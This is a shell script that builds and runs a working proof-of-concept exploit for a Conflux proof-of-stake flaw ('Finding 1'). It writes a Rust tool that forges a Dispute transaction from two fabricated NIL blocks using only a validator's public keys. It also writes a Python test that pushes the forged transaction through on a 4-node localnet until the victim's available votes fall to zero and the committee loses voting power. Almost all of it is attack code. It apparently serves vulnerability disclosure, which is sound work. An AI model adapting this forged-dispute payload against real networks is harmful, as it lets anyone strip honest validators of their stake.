#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet. Harness RACE3.
#
# PROVEN: dispute committed at attempt 17, force_propose OK=408 ERR=0,
#         victim availableVotes 2000 -> 0 on a live 4-node network.
# RACE3 fix: PoS terms advance by PoS ROUNDS (pos_round_per_term=10, ~1s each),
#            NOT by PoW block count. Poll pos_status epoch until it advances
#            before reading the committee.
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"
export ROOT_DIR

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness: RACE3-2026-12-23 (term-boundary polling)"
echo "=================================================================="

echo "[1/6] Checking toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    cargo: $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"
ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }
echo "    Build complete"

echo "[3/6] Setting up Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    venv python: $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

echo "[4/6] Creating Rust helper (JSON address + payload)..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"

cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Emit forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 {
        eprintln!("Usage: {} <bls_hex> <vrf_hex> <epoch> <round>", a[0]);
        std::process::exit(1);
    }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls key");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf key");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr,
        bls_pub_key: bls,
        vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(),
            bcs::to_bytes(&nb).unwrap(),
        )),
    });

    let mut addr_hex = String::from("0x");
    for b in addr.as_ref() { addr_hex.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": addr_hex, "payload": payload }));
}
RUST_EOF

echo "    Building dispute_payload_gen..."
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )
echo "    Helper built"

echo "[5/6] Creating Python PoC test (RACE3)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET PoC — Finding 1: forged-dispute stake forfeiture.

Any registered staker can forfeit a validator's stake using two FABRICATED NIL
blocks (round-0 QCs, no signatures). No victim key material, no real equivocation.

Design notes (all evidence-based):
  * voting is NEVER stopped: stop_voting() lives in safety-rules; is_voting=false
    freezes the pacemaker (choose_proposal_to_vote None, round stuck, committed 0).
  * every force_propose result is counted; error samples are printed.
  * PoS terms advance by PoS ROUNDS (pos_round_per_term=10, ~1s per round), NOT by
    PoW block count — so the committee check polls pos_status epoch until it moves.
"""
import os, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE3-2026-12-23 (term-boundary polling)"


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()      # 4 nodes, default config => CIP-173 inert

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]

    def banner(s):
        print("\n" + "=" * 80 + f"\n{s}\n" + "=" * 80, flush=True)

    banner(f"FINDING 1 — 4-node localnet\nharness: {HARNESS}")

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    v = infos[0]
    epoch = int(client.pos_status()["epoch"], 0)
    g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
    victim_addr, payload = g["address"], g["payload"]

    def avail():
        return int(client.pos_get_account(victim_addr)["status"]["availableVotes"], 0)

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    banner("BEFORE EXPLOIT")
    b = client.pos_get_account(victim_addr)["status"]
    print(f"victim PoS address: {victim_addr}")
    print(f"  available={int(b['availableVotes'],0)} locked={int(b['locked'],0)} "
          f"unlocked={int(b['unlocked'],0)} forfeited={int(b['forfeited'],0)}")
    cb = node0.pos_getCommittee()["currentCommittee"]
    power_before = int(cb["totalVotingPower"], 0)
    print(f"  committee members={len(cb['nodes'])} total_power={power_before}")
    assert avail() > 0

    banner("ATTACK — instrumented force_propose sweep (voting stays ON)")
    print("  evidence: 2 fabricated NIL blocks, round-0 QCs, victim PUBLIC keys only")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)

    ok_total, err_total, samples = 0, 0, []
    landed = False

    for attempt in range(40):
        blocks = client.pos_get_consensus_blocks()
        cand = []
        ch = chosen(node0)
        if isinstance(ch, dict) and "hash" in ch and "round" in ch:
            cand.append((ch["hash"], int(ch["round"], 16), "chosen"))
        if isinstance(blocks, list):
            for x in blocks:
                if isinstance(x, dict) and "hash" in x and "round" in x:
                    cand.append((x["hash"], int(x["round"], 16), "tree"))
        cand.sort(key=lambda t: t[1], reverse=True)

        if attempt == 0:
            print(f"  consensus blocks returned : {len(blocks) if isinstance(blocks,list) else type(blocks)}")
            print(f"  parent candidates (round,src): {[(r,s) for _,r,s in cand[:6]]}")
            print(f"  pos_status: {client.pos_status()}", flush=True)
        if not cand:
            print(f"  FATAL: no parent candidates; raw={blocks}")
            pytest.fail("cannot derive any parent block")

        for parent, pr, _src in cand[:2]:
            for r in (pr + 1, pr, pr + 2):
                for n in nodes:
                    try:
                        n.test_posForcePropose(hex(r), parent, [payload])
                        ok_total += 1
                    except Exception as e:
                        err_total += 1
                        if len(samples) < 6:
                            samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

        c = chosen(node0)
        if isinstance(c, dict) and "hash" in c:
            for n in nodes:
                try:
                    n.test_posForceVoteProposal(c["hash"])
                except Exception:
                    pass

        client.generate_empty_blocks(3)
        if avail() == 0:
            print(f"  dispute COMMITTED at attempt {attempt + 1}", flush=True)
            landed = True
            break
        if (attempt + 1) % 5 == 0:
            print(f"  attempt {attempt+1}/40 ok={ok_total} err={err_total} available={avail()}", flush=True)
        time.sleep(0.3)

    print(f"\n  force_propose  OK={ok_total}  ERR={err_total}", flush=True)
    for s in samples:
        print(f"  ERR: {s}", flush=True)
    assert landed, "dispute never committed — read OK/ERR counts above"

    banner("AFTER EXPLOIT")
    a = client.pos_get_account(victim_addr)["status"]
    print(f"  available={int(a['availableVotes'],0)} forfeited={int(a['forfeited'],0)} "
          f"unlocked={int(a['unlocked'],0)}")
    # forfeited() is still 0 here; it only grows at withdrawal maturity.
    assert int(a["availableVotes"], 0) == 0

    banner("IMPACT — committee at next term")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch now = {ep0}. PoS terms advance by PoS ROUNDS (10/term, ~1s each),")
    print("  NOT by PoW block count. Polling until the epoch actually advances...", flush=True)
    advanced = False
    deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20)
        time.sleep(2)
        ep = int(client.pos_status()["epoch"], 0)
        if ep > ep0:
            print(f"  epoch advanced {ep0} -> {ep}", flush=True)
            advanced = True
            break
    assert advanced, "PoS term did not advance within 300s"
    time.sleep(3)

    ca = node0.pos_getCommittee()["currentCommittee"]
    power_after = int(ca["totalVotingPower"], 0)
    print(f"  committee members={len(ca['nodes'])}  total_power {power_before} -> {power_after}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    still_there = victim_addr.replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"  victim still present in committee: {still_there}")
    assert power_after < power_before, f"committee power did not drop ({power_before} -> {power_after})"

    print("\nRESULT: VULNERABILITY CONFIRMED on a 4-node network")
    print("  forged dispute -> victim availableVotes 0 -> committee voting power reduced\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created (self-check passed)"

echo "[6/6] Running PoC on 4-node localnet..."
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup
